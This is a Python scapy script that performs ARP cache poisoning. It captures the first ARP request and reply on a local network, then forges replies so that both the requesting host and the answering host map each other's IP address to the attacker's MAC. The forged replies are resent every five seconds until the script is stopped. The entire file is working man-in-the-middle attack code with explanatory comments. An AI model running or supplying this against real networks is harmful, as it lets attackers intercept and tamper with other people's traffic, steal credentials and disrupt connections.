from scapy import sniff, ARP, Ether, conf, get_if_hwaddr, sendp, AsyncSniffer
from time import sleep
"""
Works with IPv4 packets
Assumes that the first request recieved will have a response
It takes the first ARP request recieved, labels the requester as the client, and the requestee as the server
It then forges poisoned ARP responses to both the client and server, and sends them every 5 seconds until the script is aborted.
"""

# Gets the MAC of device running this script. Default is MAC of IPv4 interface, might need to switch depending on interface used.
selfMAC = get_if_hwaddr(conf.iface)

requestARP, responseARP = [], []
serverIP, clientIP = None, None

def packet_handler(pkt):
    """
    Specifies function to be run on every packet sniffed with the AsyncSniffer below.
    """
    # If the current packet is not an ARP packet, wait for the next packet
    if ARP not in pkt:
        return

    # If the packet is an ARP request, and we haven't recieved one yet, save it along with its source and dest IPs
    if pkt[ARP].op == 1 and not requestARP:
        requestARP.append(pkt)
        global serverIP 
        serverIP = pkt[ARP].pdst
        global clientIP 
        clientIP = pkt[ARP].psrc

    # If we've recieved a request alr, and we recieve a response with IP's corresponding with the request, save it.
    elif requestARP and pkt[ARP].op == 2 and pkt[ARP].psrc == serverIP and pkt[ARP].pdst == clientIP:
        responseARP.append(pkt)

# Creates a packet sniffer than runs the method above to get a ARP request and response without 
sniffer = AsyncSniffer(filter="arp", prn=packet_handler)

# Ensures the sniffer continues sniffing until both a request and response are captured
sniffer.start()
while not responseARP: sleep(1)
sniffer.stop()


# Store the client's (request sender's) MAC addresses
clientMAC =  requestARP[0][Ether].src

# Store the server's (request reciever's) MAC address
serverMAC = responseARP[0][Ether].src

# Create ARP poisoning reply to the client, just swap out server MAC with our own, while leaving the IP the same.
client_reply = responseARP[0].copy()
client_reply[Ether].src = selfMAC
client_reply[ARP].hwsrc = selfMAC

# Create ARP poisoning reply to the server, keep the MAC as our own, but swap the IP addresses, and set dest MAC to the server
server_reply = client_reply.copy()

server_reply[Ether].dst = serverMAC
server_reply[ARP].hwdst = serverMAC

server_reply[ARP].psrc = clientIP
server_reply[ARP].pdst = serverIP

# Continue poisoning the client and server every 5 seconds until the script is aborted
while True: 
    sleep(5)
    sendp(client_reply)
    sendp(server_reply)